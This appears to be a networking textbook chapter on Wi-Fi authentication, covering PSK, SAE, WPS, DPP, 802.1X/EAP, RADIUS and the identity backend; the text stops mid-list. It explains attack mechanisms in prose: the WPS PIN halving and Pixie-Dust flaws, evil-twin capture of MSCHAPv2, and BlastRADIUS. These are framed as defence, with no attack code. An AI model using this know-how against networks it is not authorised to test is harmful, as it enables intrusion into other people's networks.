"Wi-Fi authentication" is three different things stacked on top of each other,
and conflating them is the single most common source of confusion.

1. **The 802.11 Authentication frame exchange.** Every association begins with
   an 802.11 *Authentication* management frame exchange, then an *Association*
   exchange (§7, §8.2.6). Historically this frame carried the real check
   (WEP *Shared Key*). In every modern network the Authentication frame uses
   **Open System** — it authenticates nothing, it is a handshake formality — and
   the security happens afterwards. The two exceptions still ride *in*
   Authentication frames: **SAE** (WPA3) runs its commit/confirm there (§8.2.6,
   §8.6.6), and **FILS** and **FT** (§13.10) use Authentication frames to fold
   key establishment into this early step. Authentication precedes Association;
   a station is "authenticated" then "associated" (two distinct 802.11 states).
2. **The RSN key establishment.** For WPA2/WPA3 the actual proof-of-identity is
   the **4-way handshake** over EAPOL-Key after association (§9.5, §8.6). Both
   sides must already hold the **PMK**; the handshake proves it without sending
   it and derives the session keys. So a "WPA2-PSK network" authenticates you in
   the 4-way handshake, *not* in the Authentication frame.
3. **The enterprise backend (802.1X/EAP/RADIUS).** For *-Enterprise* networks a
   whole authentication conversation happens *before* there is a PMK: the
   station runs **EAP** inside **EAPOL** to the AP, the AP relays it in
   **RADIUS** to an authentication server, and the server checks a credential
   against an identity store (§13.5–§13.8). The result is a key (the MSK) that
   *becomes* the PMK, and only then does the 4-way handshake of step 2 run.

Personal methods skip step 3; enterprise methods do all three. Keep the
boundary in mind for the rest of the chapter: **Kerberos, LDAP and SQL live in
step 3's backend, never on the air**.

## 13.3 Personal and PSK-family methods

These derive the PMK from a secret everyone on the network shares (or from no
secret at all). The client "proves identity" only by knowing the passphrase;
there is no per-user identity.

**Open (no authentication).** `key_mgmt=NONE`, `wpa=` unset. No encryption, no
auth; anyone may associate. Still common for captive-portal guest SSIDs, where
the "auth" is a higher-layer web login (§13.9).

**OWE / Enhanced Open.** `key_mgmt=OWE`. Opportunistic Wireless Encryption
(RFC 8110): an unauthenticated Diffie-Hellman in the association exchange gives
every client a unique PMK, so traffic is *encrypted* with no password — the
modern replacement for open networks. It authenticates nothing (an active MITM
is still possible), so it defends only against passive sniffing. PMF is required.
Crypto in §9.6; downgrade/transition pitfalls in §18.10.7.

**WEP (Open vs Shared Key).** Historic and broken; never deploy. Two sub-modes:
*WEP Open System* (associate freely, then every frame is RC4-encrypted under the
static key) and *WEP Shared Key* (a challenge/response in the Authentication
frame — which, perversely, leaks keystream and is *weaker* than Open). Both die
to the RC4/IV attacks of §9.3 and §18.10.1. A WEP-only network is an open
network with extra steps.

**WPA-PSK (TKIP).** `wpa=1`, RC4+TKIP. The 2003 interim fix for WEP; the 4-way
handshake and PMK model were introduced here. TKIP is deprecated (§18.10.2) and
its presence caps a BSS to legacy rates. Treat as end-of-life.

**WPA2-PSK (CCMP).** `key_mgmt=WPA-PSK`, `rsn_pairwise=CCMP`. The passphrase is
stretched through PBKDF2 (4096 iterations, SSID as salt) into a 256-bit PMK; the
4-way handshake derives the PTK (§9.4–§9.5). This is the AKM suite
`00-0F-AC:2`. It is still the most widely deployed personal method, and its
weakness is the offline attack on a captured handshake or PMKID (§18.10.4–5).

**WPA3-SAE.** `key_mgmt=SAE`. SAE (Dragonfly, §9.6) replaces the PSK-to-PMK step
with a password-authenticated key exchange in the Authentication frames, so a
captured exchange is **not** offline-crackable and the method gives forward
secrecy. PMF is mandatory. Variants: **SAE-PK** (public-key-anchored SAE, signals
in the RSNXE, §8.5.8, to stop evil-twin APs that know the password) and
**Hash-to-Element (H2E)** group derivation, which closes the Dragonblood
side-channels (§18.10.6). `sae_pwe` selects loop/H2E/both.

**WPA3-Personal transition mode.** `wpa_key_mgmt=WPA-PSK SAE` on the AP keeps
WPA2 clients working alongside WPA3 — at the cost of reopening the WPA2 offline
attack for anyone who forces the WPA2 path (§9.6, §18). A WPA3-only,
PMF-required SSID is the hardened target.

**The PSK vs the PMK.** The passphrase you type is *not* the PMK. For WPA2-PSK
the PMK is `PBKDF2(passphrase, SSID, 4096, 256)`; for SAE it is the output of
the Dragonfly exchange. The 4-way handshake then derives the per-session PTK
from PMK + ANonce + SNonce + both MACs. One passphrase, one PMK per SSID, a
fresh PTK per association (§9.5).

## 13.4 Onboarding: WPS and Wi-Fi Easy Connect (DPP)

WPS and DPP are not ciphers and not link-layer auth modes; they are ways to
**get a credential onto a device** — credential-provisioning protocols that ride
on EAP (WPS) or on their own public-key exchange (DPP) and end by handing the
station a PSK or connector it then uses with the methods of §13.3.

### 13.4.1 WPS (Wi-Fi Protected Setup)

**What it is, and its status.** Wi-Fi Protected Setup is the Wi-Fi Alliance's
2007 easy-onboarding certification; the underlying protocol is **Wi-Fi Simple
Configuration (WSC)**. It lets a user with no understanding of PSKs join or
provision a network by pushing a button or typing a short PIN, and the AP hands
over the real WPA2/WPA3 credential. It is an **onboarding protocol layered on
EAP (EAP-WSC)** — *not* an 802.11 link-layer authentication mode: the method it
provisions (WPA2-PSK, WPA3-SAE) is what secures the link afterwards. In 2026 WPS
is **deprecated**: the PIN method is structurally broken (below), and the Wi-Fi
Alliance's successor is **Wi-Fi Easy Connect / DPP** (§13.4.2). Keep it off
unless you have a specific need, and then PBC only.

![Figure 13.3: the WPS EAP-WSC registration protocol M1-M8, and the PIN flaw](diagrams/ch13-wps-flow.svg)

#### Roles and topologies

- **Enrollee** — the new device that lacks the network settings.
- **Registrar** — the party that holds the PIN and *issues* the credential. An
  **internal registrar** runs inside the AP (the common case: push the AP's
  button, enroll a laptop). An **external registrar** is a separate device
  (e.g. a Windows "Connect Now" box, or an attacker) that configures the AP over
  the air by proving knowledge of the AP's PIN.
- **AP / Authenticator** — hosts the network and **proxies** EAP-WSC between
  enrollee and registrar.

The two topologies that matter for security are **AP-as-registrar** (device
enrolls to the AP) and **external-registrar** (something configures the AP). The
external-registrar PIN path is the one the online brute force abuses, which is
why hardened APs lock it (`ap_setup_locked=1`).

#### Methods (config_methods)

The AP advertises which `config_methods` it supports:

- **PBC (Push-Button Configuration)** — press a physical or virtual button on
  both ends within a ~120-second "walk-time" window. Device Password ID =
  **PushButton (0x0004)**; there is **no PIN** to brute-force (its risk is an
  active session-overlap push during the window).
- **PIN** — an 8-digit device PIN. *Label/display* PIN: the enrollee's PIN is
  printed/shown and typed into the AP (internal registrar). *Keypad* PIN: the
  AP's PIN is typed into the client (external registrar). Device Password ID =
  **Default (0x0000)**.
- **NFC** — tap to exchange the credential or a password token (out of band).
- **USB / flash (legacy OOB)** — carry settings on a USB key; obsolete.

#### The EAP-WSC registration protocol (M1-M8)

WPS runs as an EAP method using the **EAP Expanded Type**, vendor **WFA
(0x00372A)**, vendor type **SimpleConfig (0x01)** — confirmed on the wire in the
lab as `vendor=14122 method=1 (WSC)` (14122 = 0x372A). After 802.11 Open-System
auth + association and EAP initiation, the eight-message registration protocol
runs between enrollee and registrar (frame/IE wire format in §8.5.7):

| Msg | Dir | Carries |
|---|---|---|
| **M1** | E → R | enrollee nonce N1, DH public key PKe, UUID-E, Config Methods, Device Password ID |
| **M2** | R → E | N1, N2, DH public key PKr, Authenticator |
| **M3** | E → R | E-Hash1, E-Hash2 (commit to the two PIN halves) |
| **M4** | R → E | R-Hash1/2, `Enc(R-S1)` — proves knowledge of PIN half 1 |
| **M5** | E → R | `Enc(E-S1)` |
| **M6** | R → E | `Enc(R-S2)` — proves knowledge of PIN half 2 |
| **M7** | E → R | `Enc(E-S2 ‖ ConfigData)` |
| **M8** | R → E | `Enc(ConfigData)` = SSID + auth/enc type + **network key** |

Both sides run a **Diffie-Hellman** exchange (PKe/PKr) to derive AuthKey and
KeyWrapKey; `Enc()` is AES-CBC under KeyWrapKey. **E-Hash1/E-Hash2** are HMAC
commitments to the two halves of the PIN using secret nonces **E-S1/E-S2**. M8
delivers the actual credential (the **ConfigData** / Credential attribute). On
failure the peer sends an **EAP-NACK**.

#### The PIN design flaw

The 8-digit PIN's last digit is a **checksum** of the first seven, so there are
only 10⁷ PINs. Worse, the protocol validates the PIN **in two halves**: a NACK
after **M4** tells an attacker the **first half** (4 digits) was wrong, and a
NACK after **M6** tells them the **second half** (3 meaningful digits) was wrong.
That cuts an online brute force from 10⁸ to **10⁴ + 10³ ≈ 11,000** attempts, and
many APs shipped without lockout or rate-limiting — the **Reaver/Bully** online
attack. **Pixie-Dust** is worse still: when an AP generates the secret nonces
**E-S1/E-S2** with weak or zero entropy (several Ralink/MediaTek/Realtek/Broadcom
defaults), E-Hash1/E-Hash2 can be cracked **offline from a single M3**, recovering
the PIN in seconds. Mechanism here; the tools and CVEs are §18.5 / §18.10.3 —
never run a WPS crack from this chapter's lab.

#### WPS on Linux

- **AP (hostapd.conf):** `wps_state=0` (off) / `1` (unconfigured) / `2`
  (configured); `eap_server=1`; `config_methods=label virtual_display
  virtual_push_button keypad` (WPS 2.0 remaps bare `display`/`push_button` to the
  `virtual_*` forms); `ap_setup_locked=1` to forbid external-registrar AP-PIN
  config; `device_name`, `manufacturer`, `model_name`, `uuid`; `ap_pin=` for the
  AP's own PIN. Control at runtime: `hostapd_cli wps_pbc` (arm push-button),
  `wps_pin <uuid|any> <PIN>`, `wps_check_pin`, `wps_cancel`, `wps_ap_pin`.
- **Client (wpa_cli):** `wps_pbc [BSSID]` (push-button), `wps_pin [BSSID] [PIN]`
  (enrollee PIN, internal registrar), `wps_reg <BSSID> <AP-PIN>` (act as external
  registrar), `wps_cancel`.
- **NetworkManager** exposes WPS-PBC through its connection API; **iwd**
  deliberately supports only **WSC/WPS push-button and PIN as an enrollee** and
  takes a conservative stance (no external-registrar AP configuration). A scan
  shows WPS capability: `iw dev wlan0 scan` decodes the WPS IE, and
  `wpa_cli scan_results` tags the BSS `[WPS]`.

#### In the lab

`examples/auth/auth-wps.sh` (virtual radios) brings up a `wps_state=2` AP and
does a real **WPS-PBC** enrollment. The scan decodes the WPS IE
(`results/auth-wps-scan.txt`):

```text
WPS:  * Version: 1.0
      * Wi-Fi Protected Setup State: 2 (Configured)
      * UUID / Manufacturer / Model / Device name: Lab-WPS-AP
      * Config methods: Label, Display, Keypad
      * Version2: 2.0
# wpa_cli scan_results flags it:
02:00:00:00:00:00 ... [WPA2-PSK-CCMP][WPS][ESS]  lab-wps
```

The push-button enrollment runs the full EAP-WSC exchange
(`results/auth-wps-pbc.txt`): the AP receives **M1** (Enrollee Nonce, Device
Password ID 4 = PushButton), the enrollee receives **M2/M4/M6/M8**, decrypts the
**Credential**, and associates with the provisioned PSK:

```text
hostapd: WPS-PBC-ACTIVE ... CTRL-EVENT-EAP-PROPOSED-METHOD vendor=14122 method=254
         WPS: Received M1 ... Device Password ID 4
wpa_supplicant: EAP vendor 14122 method 1 (WSC) selected
         WPS: Received M2 / M4 / M6 / M8 ... WPS: Received Credential
         WPS-SUCCESS ... CTRL-EVENT-CONNECTED
# the provisioned network:
ssid=lab-wps  key_mgmt=WPA2-PSK  wpa_state=COMPLETED
```

So the credential-provisioning path is **demonstrated end to end** on hwsim. The
**PIN brute force / Pixie-Dust is described, not run** (that is §18, against its
own lab AP).

#### Hardening

Disable WPS entirely (`wps_state=0`) on anything you control — it is the single
easiest router foothold. If you must keep onboarding, prefer **PBC-only**, never
the PIN external-registrar path; set `ap_setup_locked=1`; and move to **DPP**
where clients support it. Cross-reference §12 (AP hardening) and §18.5.

### 13.4.2 Wi-Fi Easy Connect (DPP)

**Wi-Fi Easy Connect / DPP (Device Provisioning Protocol)** is the modern,
public-key replacement for both WPS and manual PSK entry, standardized by the
Wi-Fi Alliance and the recommended onboarding for WPA3. A **Configurator** (a
phone, an AP) provisions an **Enrollee**:

- **Bootstrapping** establishes trust in the enrollee's public key out of band —
  typically a **QR code** scanned by the configurator, or **PKEX**
  (Password-authenticated Key Exchange) over the air.
- The **DPP Authentication + Configuration** exchange then delivers a
  **connector** (for DPP/SAE networks) or a legacy PSK/passphrase.

DPP scales to headless IoT (no keypad, no shared PSK) and has **no PIN to brute
force** — the structural fix for WPS's flaw. Linux support: hostapd and
wpa_supplicant implement DPP (`key_mgmt=DPP`; control commands `DPP_QR_CODE`,
`DPP_BOOTSTRAP_GEN`, `DPP_CONFIGURATOR_ADD`, `DPP_LISTEN`, `DPP_AUTH_INIT`),
needing a build with CONFIG_DPP. It is an onboarding/auth layer on top of SAE or
PSK, not a cipher of its own.

**WPS vs DPP in one line:** WPS provisions a shared PSK over a PIN/PBC EAP
exchange with a broken-by-design PIN; DPP provisions a per-device public-key
connector with QR/PKEX bootstrapping and no PIN — prefer DPP.

## 13.5 Enterprise: 802.1X and the EAP architecture

Enterprise Wi-Fi gives every user (or device) a *distinct* credential and a
*per-session* PMK, by borrowing the wired **IEEE 802.1X** port-access model.

**Three roles (802.1X-2020).**

- **Supplicant** — the client; `wpa_supplicant` or `iwd`. (The name of the
  daemon is this role.)
- **Authenticator** — the AP (`hostapd`), acting as a **pass-through**: it does
  not evaluate the credential, it shuttles EAP between the supplicant and the
  server and enforces the port state.
- **Authentication server** — a **RADIUS** server (§13.7). hostapd can also *be*
  the server with its built-in EAP server (`eap_server=1`), which is how the lab
  in §13.12 runs EAP without external RADIUS.

**Controlled and uncontrolled port.** The authenticator models the station's
link as two logical ports. The **uncontrolled port** passes only EAPOL frames
(the authentication conversation). The **controlled port** — all user data —
stays **blocked** until authentication succeeds, then opens. In the lab log this
is literally `IEEE 802.1X: unauthorizing port` at the start and
`authorizing port` on success.

**EAPOL carries EAP.** On the link, EAP packets travel inside **EAPOL** (EAP
over LAN, EtherType 0x888E; frame layout in §8.6.1). The AP re-packages the same
EAP payload into RADIUS **EAP-Message** attributes toward the server. EAP itself
(RFC 3748) is just a container-and-negotiation protocol; the *method* (TLS, PEAP,
…) does the real work (§13.6).

**MSK → PMK.** A key-deriving EAP method produces a **Master Session Key (MSK)**,
"at least 64 octets" per RFC 3748. The server ships it to the authenticator
inside RADIUS (as the MS-MPPE key pair, §13.7); the authenticator uses the
**first 256 bits of the MSK as the PMK** (per IEEE 802.11 / RFC 5247) and runs
the ordinary 4-way handshake. So enterprise and personal converge at the PMK:
only the *way the PMK is obtained* differs.

![Figure 13.2: EAPOL to the AP, EAP over RADIUS to the server, MSK to PMK](diagrams/ch13-eap-radius.svg)

**WPA2 vs WPA3 Enterprise.** The AKM selector differs:

- **WPA2-Enterprise** — `key_mgmt=WPA-EAP` (AKM `00-0F-AC:1`), CCMP.
- **WPA3-Enterprise** — adds `WPA-EAP-SHA256` (AKM `00-0F-AC:5`) and requires
  PMF, otherwise the same EAP methods.
- **WPA3-Enterprise 192-bit (CNSA / Suite B).** `key_mgmt=WPA-EAP-SUITE-B-192`
  (AKM `00-0F-AC:12`): a coherent high-assurance suite — **GCMP-256** data
  cipher, **HMAC-SHA384** KDF/integrity, and **ECDHE/ECDSA over P-384**
  (secp384r1) in the TLS tunnel, with PMF required. It constrains the EAP method
  to certificate-based, P-384-capable TLS (effectively EAP-TLS). *(Cipher/KDF
  details in §9; the P-384/GCMP-256/SHA384 specifics were not re-verified
  against the hostap docs for this edition — see caveats.)*

## 13.6 The EAP method zoo

The method is negotiated: the server proposes one, the supplicant may **NAK** to
another it prefers. Methods split into **tunnelled** (an outer TLS method
protects an inner "phase 2" credential) and **non-tunnelled**. On Linux the
supplicant side is `eap=`/`phase1=`/`phase2=` in a network block; the server
side is hostapd's integrated EAP server or FreeRADIUS's `rlm_eap` (§13.7).

**EAP-TLS** (RFC 5216; over TLS 1.3, **RFC 9190**; IANA type 13). Mutual
certificates: the client proves identity with a **client certificate**, no
password. Strongest and phishing-resistant, but needs a client-cert PKI
(enrollment, renewal, revocation). Server cert required. wpa_supplicant:
`eap=TLS`, `client_cert=`, `private_key=`, `ca_cert=`.

**EAP-TTLS** (RFC 5281, Informational; type 21). Outer TLS (server cert only),
then an inner credential over a generic tunnel: **PAP, CHAP, MS-CHAP, MSCHAPv2
or EAP-GTC**. PAP-in-TTLS is handy because the server can verify against a
backend that only stores a plaintext-equivalent (e.g. an LDAP bind).
wpa_supplicant: `eap=TTLS`, `phase2="auth=PAP"` (or `MSCHAPV2`).

**PEAP** (no RFC — Microsoft/Cisco; type 25). Outer TLS (server cert only), inner
EAP — almost always **EAP-MSCHAPv2** (`peaplabel`/`peapver` tune the variants),
sometimes **EAP-GTC** for OTPs. Ubiquitous because it validates against Active
Directory passwords. **Only safe if the client validates the server certificate**
(`ca_cert` + a pinned name): without it, an evil twin harvests the MSCHAPv2
challenge/response for offline cracking (§18.6, §18.10.9).

**EAP-FAST** (RFC 4851; PAC provisioning RFC 5422; type 43). Cisco's tunnelled
method using a **PAC** (Protected Access Credential) instead of, or alongside, a
server cert. Largely superseded by TEAP.

**EAP-TEAP** (RFC 7170, **obsoleted by RFC 9930 in 2026**; type 55). The
**standards-track tunnelled method** — the modern, vendor-neutral successor in
spirit to PEAP and EAP-FAST, with chained inner methods and in-tunnel EAP. Still
thin on client support in 2026; worth tracking.

**EAP-PWD** (RFC 5931, Informational; updated by RFC 8146; type 52). A
password-only method using the same Dragonfly PAKE as SAE — no server cert, no
PKI, yet resistant to offline dictionary attack. Good where certificates are
impractical; limited deployment. wpa_supplicant: `eap=PWD`.

**EAP-SIM / EAP-AKA / EAP-AKA'** (RFC 4186 / 4187 / 5448, the last updated by
**RFC 9048**; types 18 / 23 / 50). SIM-credential methods for carrier Wi-Fi and
**Passpoint** (§13.9): the credential is the (U)SIM, authenticated against the
operator's HLR/HSS. AKA' adds key separation and is the current one. On Linux,
wpa_supplicant with `pcsc`/PC-SC or a stored Milenage triplet file.

**EAP-GTC** (Generic Token Card, defined in RFC 3748; type 6). Carries a
cleartext token/OTP; only safe as the *inner* method of PEAP/TTLS/TEAP.

**LEAP** (Cisco proprietary, no RFC; IANA type 17 "EAP-Cisco Wireless").
Historic and broken (offline MSCHAPv1 crack, `asleap`); do not use.

**EAP-MD5** ("MD5-Challenge", RFC 3748; type 4). A password hash challenge that
derives **no key** — so it cannot produce an MSK/PMK and is **unusable for
Wi-Fi** (fine only on wired 802.1X). Also one-way (no server auth). Avoid.

**EAP-POTP** (RFC 4793; type 32) and other niche methods exist for one-time-
password tokens; rare on Wi-Fi.

**TLS 1.3 note (RFC 9190).** EAP-TLS and the TLS-based tunnels gain TLS 1.3:
stronger ciphers, encrypted handshake (the client cert is no longer sent in the
clear), and a cleaner key schedule. Modern wpa_supplicant/hostapd/FreeRADIUS
negotiate it when both ends support it.

**Method summary.** Status reflects 2026 practice; "server cert" is whether the
*supplicant* must validate one; "inner" is the phase-2 credential for tunnelled
methods.

| EAP method | Type | Credential | Server cert? | Inner (phase 2) | Status / notes | wpa_supplicant |
|---|---|---|---|---|---|---|
| **EAP-TLS** | 13 | client certificate | yes | — | **best**; TLS 1.3 = RFC 9190 | `eap=TLS client_cert= private_key= ca_cert=` |
| **EAP-TTLS** | 21 | password (or cert) | yes | PAP/CHAP/MSCHAPv2/GTC | good; flexible backend | `eap=TTLS phase2="auth=PAP"` |
| **PEAP** | 25 | password | yes | EAP-MSCHAPv2 / EAP-GTC | common (AD); **validate server cert** | `eap=PEAP phase2="auth=MSCHAPV2"` |
| **EAP-FAST** | 43 | password + PAC | optional | MSCHAPv2/GTC | legacy Cisco; see TEAP | `eap=FAST phase1="fast_provisioning=2"` |
| **EAP-TEAP** | 55 | password/cert | yes | chained EAP | modern std (RFC 9930); sparse support | `eap=TEAP` |
| **EAP-PWD** | 52 | password | no | — | PAKE, no PKI; niche | `eap=PWD` |
| **EAP-SIM/AKA/AKA'** | 18/23/50 | (U)SIM | no (SIM) | — | carrier / Passpoint | `eap=AKA'` (+ pcsc) |
| **EAP-GTC** | 6 | token/OTP | inner only | — | OTP, inside a tunnel | `phase2="auth=GTC"` |
| **LEAP** | 17 | password | no | — | **broken**; never | — |
| **EAP-MD5** | 4 | password hash | no | — | **no key → unusable for Wi-Fi** | — |

## 13.7 RADIUS and the AAA backend

**RADIUS** (Remote Authentication Dial-In User Service) is the protocol between
the authenticator and the authentication server. Core specs:
**RFC 2865** (authentication), **RFC 2866** (accounting), **RFC 3579** (carrying
EAP), **RFC 3580** (802.1X usage guidelines).

**The flow.** For each authentication the AP sends an **Access-Request**; the
server answers **Access-Challenge** (continue the EAP conversation — many rounds
for a TLS tunnel), and finally **Access-Accept** or **Access-Reject**. For
accounting, **Accounting-Request** / **-Response** (session start/stop/interim).

**Key attributes.**

- **User-Name** — the (outer) identity.
- **EAP-Message** — the EAP packet, fragmented across attributes (RFC 3579).
- **Message-Authenticator** (attribute 80, RFC 2869) — an HMAC-MD5 over the
  packet keyed by the shared secret; **MUST** be present on any packet carrying
  EAP-Message. It is the integrity control at the heart of the BlastRADIUS
  mitigation (below).
- **MS-MPPE-Recv-Key / MS-MPPE-Send-Key** (vendor-specific, Microsoft vendor id
  311, RFC 2548) — carry the **MSK** material from the server to the AP in the
  Access-Accept, encrypted under the shared secret. This is how the PMK reaches
  the authenticator.

**The shared secret** keys the Response Authenticator and Message-Authenticator
between *this AP and this server* — it is **not** the user's credential and never
travels. It must be long and random per client (§18.6).

**Transports.** Classic RADIUS is **UDP 1812** (auth) / **1813** (accounting)
(legacy 1645/1646). Because UDP RADIUS leans on MD5, newer transports wrap it in
TLS: **RadSec / RADIUS-over-TLS** (RFC 6614, TCP **2083**), **RADIUS-over-TCP**
(RFC 6613) and **RADIUS-over-DTLS** (RFC 7360) — all Experimental-track but
widely deployed, and the long-term fix for the UDP/MD5 weaknesses.

**CoA and Disconnect.** **Dynamic Authorization** (RFC 5176, UDP **3799**) lets
the server push changes to an *existing* session: **CoA-Request** (change
authorization — move a VLAN, apply a filter) and **Disconnect-Request** (kick the
session). This is what a NAC platform or a captive portal uses to re-authorize a
client after web login (§13.9).

**BlastRADIUS (CVE-2024-3596).** A MITM on the AP↔server path can forge a
reject into an **Access-Accept** by exploiting an MD5 chosen-prefix collision in
the Response Authenticator of **UDP RADIUS without Message-Authenticator**. It
does not recover the secret or credentials, and EAP is not practically
exploitable because RFC 2869 already mandates Message-Authenticator for
EAP-Message packets. Mitigation: require Message-Authenticator on all
requests/responses, and move to RADIUS/(D)TLS. Full treatment in §18.10.9.

**FreeRADIUS on Linux (brief).** The reference open server. Minimal moving parts
(Debian `/etc/freeradius/3.0/`):

```ini
# clients.conf - a NAS (the AP) that may send Access-Requests
client lab-ap {
    ipaddr = 127.0.0.1
    secret = <long-random>
    require_message_authenticator = yes      # BlastRADIUS mitigation
}
```

```ini
# mods-config/files/authorize - the identity store (here a flat file)
peapuser  Cleartext-Password := "..."        # needed for MSCHAPv2
"user@lab" Auth-Type := Accept               # EAP-TLS: cert is the credential
```

The **EAP server** lives in `mods-available/eap` (`default_eap_type`, the TLS
server certificate for PEAP/TTLS/TLS). **Proxying and realms**: a username of the
form `user@realm` can be proxied to another RADIUS server
(`proxy.conf`/`realms`) — the basis of eduroam and Passpoint roaming.
**Accounting** records session start/stop/volume. Full config files:
`examples/auth/radius/`.

## 13.8 The identity store, and where Kerberos actually fits

RADIUS *authenticates the EAP exchange*; it then checks the credential against a
**backend identity store**. This is the step people wrongly call "Kerberos
Wi-Fi", so be precise.

**Backends.** FreeRADIUS can resolve the credential against a flat file,
**SQL** (`rlm_sql`), **LDAP** (`rlm_ldap`), **Kerberos** (`rlm_krb5`, packaged as
`freeradius-krb5`), or **Active Directory**. The method dictates what the backend
must be able to do:

- **EAP-TLS** — validate a client certificate against a CA (a **PKI**, possibly
  **AD Certificate Services**). No password store involved.
- **PEAP/TTLS-MSCHAPv2** — the server must recompute MSCHAPv2, so it needs the
  NT hash. Against AD this is done by `rlm_mschap` calling Samba/**winbind
  `ntlm_auth`**, which speaks **NTLM/MS-CHAP to the domain controller** — **not
  raw Kerberos on the wire**.
- **TTLS-PAP / EAP-GTC** — a plaintext-equivalent the server can bind with (an
  LDAP bind, or `rlm_krb5` obtaining a TGT to verify the password).

**Where Kerberos fits — plainly, without overclaiming.**

- Kerberos is **not an 802.11 link-layer authentication method** and does **not
  run inside EAPOL**. There is **no EAP-Kerberos method** in the IANA EAP
  method-type registry (the only "GSS-API" entry there is an EAP *lower layer*,
  RFC 7055 — not a Wi-Fi method, and not used for Wi-Fi).
- It appears **behind RADIUS, inside the identity store**: an AD-backed RADIUS
  server uses Kerberos/NTLM internally to validate the account (with MSCHAPv2 it
  is NTLM via `ntlm_auth`; `rlm_krb5` can verify a cleartext password by getting
  a TGT).
- It appears **at the application layer, after** the device is on the network:
  once associated and IP-configured, the user's Kerberos SSO (logon tickets to
  file shares, web SSO) runs over the now-encrypted link — unrelated to the Wi-Fi
  association.
- Historic/niche **EAP-GSS / "EAP-Kerberos"** drafts and **PANA** (RFC 5191, a
  UDP EAP lower layer, not 802.11) exist but are essentially unused for Wi-Fi.

So: a correct sentence is "our Wi-Fi uses PEAP-MSCHAPv2 against RADIUS, which
validates users in Active Directory (NTLM)", **not** "our Wi-Fi uses Kerberos".

**TACACS+ (one honest paragraph).** TACACS+ (Cisco) is an AAA protocol too, but
for **device administration** — authenticating and authorizing *admins logging
into the AP/switch/controller CLI*, with per-command authorization and full-
packet encryption. It is **not** used for Wi-Fi *client* authentication; that is
RADIUS's job. Mentioned so the two are not confused.

## 13.9 MAC authentication, captive portals, and Passpoint

Higher-layer or onboarding "authentication" that sits beside the link-layer
methods.

**MAC Authentication Bypass (MAB).** The AP sends the client's **MAC address** as
the username/password in a RADIUS Access-Request; the server accepts known MACs.
Weak (MACs are spoofable and sent in the clear) but the only option for devices
that cannot do 802.1X (some IoT, printers). Use as a fallback with tight
authorization, never as primary auth.

**Captive portals (web auth).** The SSID is Open or OWE; the client associates,
then a **web login** (or click-through) gates Internet access. Enforcement is at
a gateway, re-authorized via RADIUS **CoA** (§13.7) once the user logs in. The
Wi-Fi association is unauthenticated; the "auth" is entirely above layer 2.

**Passpoint / Hotspot 2.0.** A Wi-Fi Alliance framework for *automatic*,
secure roaming onto enterprise-grade public Wi-Fi. Before associating, the client
queries the AP with **ANQP** (Access Network Query Protocol, 802.11u) to learn
the network's **roaming consortiums**, realms and supported EAP methods, then
associates with **WPA2/WPA3-Enterprise** using **EAP-SIM/AKA'** (carrier SIM) or
**EAP-TLS** (a provisioned profile), with optional **online sign-up**. It turns
"public Wi-Fi" into something closer to cellular roaming — real auth, real
encryption, no portal.

## 13.10 Authentication acceleration: 802.11r and 802.11ai

Not new credentials — ways to make an *already-authenticated* identity roam or
reconnect fast. Cross-reference §9 (key hierarchy) and §7.1 (roaming).

**802.11r — Fast BSS Transition (FT).** Pre-distributes key material across the
APs of a mobility domain so a roam skips the full 802.1X/4-way exchange,
cutting handoff to a few milliseconds (voice/video survive the roam). It adds FT
AKMs: `FT-PSK` (`00-0F-AC:4`), `FT-SAE` (`:9`), `FT-EAP` (`:3`), `FT-EAP-SHA384`
(`:13`). FT runs its key confirmation in the **Authentication frames** (§8.2.6,
§8.5.9). wpa_supplicant/iwd implement it.

**802.11ai — FILS (Fast Initial Link Setup).** Folds authentication, key
establishment and even DHCP into the initial Authentication/Association frames
(FILS AKMs `00-0F-AC:14`–`:17`), for sub-100-ms first connects in dense
deployments. Uses EAP (re-auth, RFC 6696) or a cached PMK with a fresh ephemeral
DH. Niche but standardized.

## 13.11 Master comparison and decision guide

**Master table.** "Layer" is where the proof happens: **link** = 802.11
Auth/Assoc or the RSN handshake on the air; **backend** = an AAA server off the
AP. Ciphers are cross-referenced to §9; recommendations are for 2026.

| Method | Pers/Ent | Layer | Credential | `key_mgmt` (AKM) | Cipher (§9) | 2026 verdict |
|---|---|---|---|---|---|---|
| Open | — | none | none | `NONE` | none | guest + portal only |
| OWE | personal | link (DH) | none | `OWE` (18) | CCMP | **use** for open SSIDs |
| WEP | personal | link | static key | — | RC4 | **remove** |
| WPA-PSK/TKIP | personal | link (4-way) | passphrase | `WPA-PSK` (2) | TKIP | **remove** |
| WPA2-PSK | personal | link (4-way) | passphrase | `WPA-PSK` (2) | CCMP | ok; prefer SAE |
| WPA3-SAE | personal | link (SAE+4-way) | passphrase | `SAE` (8) | CCMP/GCMP-256 | **preferred** home/SMB |
| SAE-PK | personal | link | passphrase + PK | `SAE` (+RSNXE) | CCMP | public/shared SSIDs |
| WPS-PIN | onboarding | link | PIN | (sets PSK) | — | **remove** |
| DPP | onboarding | link | public key (QR/PKEX) | `DPP` | CCMP/GCMP | emerging; IoT |
| WPA2-Enterprise | enterprise | link+backend | per-user (EAP) | `WPA-EAP` (1) | CCMP | ok; add PMF |
| WPA3-Enterprise | enterprise | link+backend | per-user (EAP) | `WPA-EAP-SHA256` (5) | CCMP/GCMP | **preferred** org |
| WPA3-Ent 192-bit | enterprise | link+backend | client cert | `WPA-EAP-SUITE-B-192` (12) | GCMP-256 | high assurance |
| FT-* (11r) | both | link | (accelerates above) | `FT-PSK/SAE/EAP` | per base | enable for roaming |
| MAB | enterprise | backend | MAC | `WPA-EAP` + MAB | CCMP | fallback only |
| Captive portal | — | app | web login | `NONE`/`OWE` | none/CCMP | guest |

**Decision guide.**

- **Home / small office** — WPA3-SAE, PMF required; WPA2/WPA3 transition only if
  old clients force it. Long random passphrase. WPS and WEP off.
- **SMB without a RADIUS server** — WPA3-SAE (per-site passphrase), or stand up
  FreeRADIUS for per-user auth if credentials must be revocable.
- **Enterprise** — WPA2/WPA3-Enterprise with **EAP-TLS** (client-cert PKI) where
  you can run a PKI; otherwise **PEAP/TTLS-MSCHAPv2 with strict server-cert
  validation pushed by policy**. PMF required. Consider 192-bit for high
  assurance. Use 802.11r for voice roaming.
- **Guest** — OWE (encrypted, no password) or Open + captive portal; isolate from
  the corporate VLAN.
- **IoT / headless** — DPP where supported; else a dedicated WPA3-SAE SSID (or
  MAB with tight authorization) on an isolated VLAN.

**What to deprecate (box).**

> Remove or forbid: **WEP** (any), **WPA/TKIP**, **WPS-PIN**, **LEAP**,
